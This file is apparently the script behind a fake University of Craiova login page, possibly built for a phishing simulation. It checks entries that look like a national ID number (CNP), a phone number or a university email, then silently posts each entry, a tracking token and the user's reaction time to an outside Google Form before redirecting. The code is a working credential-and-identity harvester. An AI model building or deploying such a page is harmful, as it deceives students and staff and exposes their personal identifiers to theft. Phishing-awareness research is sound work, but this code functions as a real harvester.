var FORM_ID = "1FAIpQLSdWXlhdmEPK7-LM19T3I-6A0VuazQAnpHmlHspRdSqmMr0FXA";

var entryEvent = "entry.2087877708";     // event type
var entryUser = "entry.564419686";       // user
var entryTimestamp = "entry.1170617767"; // time + reaction

// ===== TOKEN UNIC (browser) =====
function getToken() {
    let t = localStorage.getItem("session_token");
    if (!t) {
        t = crypto.randomUUID();
        localStorage.setItem("session_token", t);
    }
    return t;
}

var token = getToken();

// ===== TIMP DESCHIDERE PAGINĂ =====
var pageOpenTime = Date.now();

// ===== SEND TO GOOGLE FORMS (METODA MODERNĂ - 100% SILENȚIOASĂ) =====
function send(eventType, user, reaction) {

    var ts = new Date().toISOString().replace("T", " ").substring(0, 19);
    var url = "https://docs.google.com/forms/d/e/" + FORM_ID + "/formResponse";

    // Pregătim datele pentru a fi trimise exact cum le așteaptă Google Forms
    var formData = new URLSearchParams();
    formData.append(entryEvent, eventType);
    formData.append(entryUser, user || "");
    formData.append(entryTimestamp, ts + (reaction ? " | reaction: " + reaction + "s" : ""));

    // Trimitem datele în fundal folosind Fetch
    fetch(url, {
        method: "POST",
        mode: "no-cors", // ESENȚIAL: Această setare previne blocajele de securitate ale browserului (CORS) și asigură o trimitere silențioasă
        headers: {
            "Content-Type": "application/x-www-form-urlencoded"
        },
        body: formData.toString()
    }).catch(function(error) {
        // În caz de eroare (ex: pică netul), utilizatorul nu va vedea nimic pe ecran
        console.error("Eroare trimitere fundal:", error);
    });
}

$(document).ready(function () {

    // =========================
    // 1. PAGE OPENED (ONCE / TOKEN)
    // =========================
    if (!localStorage.getItem("opened_" + token)) {
        send("page_opened", token, "");
        localStorage.setItem("opened_" + token, "1");
    }

    $("#frmVerCnp").on("submit", function (event) {
        event.preventDefault();

        var inputVal = $("#inputCNP").val().trim().toLowerCase();

        var errorContainer = $("#frmErrorMsg");
        var errorText = $("#frmErrorMsg span");

        errorContainer.hide();

        // =========================
        // VALIDĂRI (PĂSTRATE EXACT)
        // =========================
        var cnpPattern = /^\d{13}$/;
        var phonePattern = /^(07\d{8}|02\d{8}|03\d{8}|\+407\d{8})$/;

        var isStudent = /^[a-z\-]+\.[a-z\-]+\.[a-z0-9]{3}@student\.ucv\.ro$/.test(inputVal);
        var isProfessor = /^[a-z\.\-]+@(edu\.ucv\.ro|inf\.ucv\.ro|ucv\.ro|adm\.ucv\.ro)$/.test(inputVal);

        // =========================
        // 2. USER ENTERED (DOAR VALID)
        // =========================
        if (inputVal.length > 3) {
            send("user_entered", inputVal, "");
        }

        // =========================
        // REACTION TIME
        // =========================
        var reactionTime = ((Date.now() - pageOpenTime) / 1000).toFixed(2);

        // =========================
        // 3. LOGIN SUCCESS (ONCE / TOKEN)
        // =========================
        function success(type) {

            if (localStorage.getItem("success_" + token)) return;
            localStorage.setItem("success_" + token, "1");

            send(
                "login_success_" + type,
                inputVal,
                reactionTime
            );
        }

        // =========================
        // VALIDARE FINALĂ (TALELE)
        // =========================
        // =========================
        // VALIDARE FINALĂ (REPARATĂ)
        // =========================
        
        // Funcție pentru redirecționare cu delay de 0.8 secunde
        function redirectWithDelay(url) {
            setTimeout(function() {
                window.location.href = url;
            }, 800); 
        }

        if (cnpPattern.test(inputVal)) {
            success("cnp");
            redirectWithDelay("simulare.html?tip_cont=cnp");
            return;
        }

        if (phonePattern.test(inputVal)) {
            success("phone");
            redirectWithDelay("simulare.html?tip_cont=telefon");
            return;
        }

        if (isStudent) {
            success("student");
            redirectWithDelay("simulare.html?tip_cont=student");
            return;
        }

        if (isProfessor) {
            success("professor");
            redirectWithDelay("simulare.html?tip_cont=cadru_didactic");
            return;
        }

        // =========================
        // ERRORS (NU TRIMITE LOGIN)
        // =========================
         if (inputVal.length <= 3) {
            errorText.html(
                "Codul introdus a returnat date conflictuale!<br>" +
                "Folosiți altă modalitate de conectare!<br>" +
                "În cazul în care considerați necesar anunțați administratorii aplicației!"
            );
        } else {
            errorText.html(
                "Codul introdus de dumneavoastră nu se regăsește în baza de date!<br>" +
                "<ul style='margin-top:8px; margin-left:0; padding-left:45px; text-align:left; line-height:1.5;'>" +
                "<li>Încercați altă metodă de conectare (pentru informații suplimentare, consultați help-ul de mai jos)!</li>" +
                "<li>Dacă doriți înregistrarea unui cont nou, accesați link-ul Inregistreaza un cont nou (preînscriere)!</li>" +
                "</ul>"
            );
        }

        errorContainer.show();
    });
});
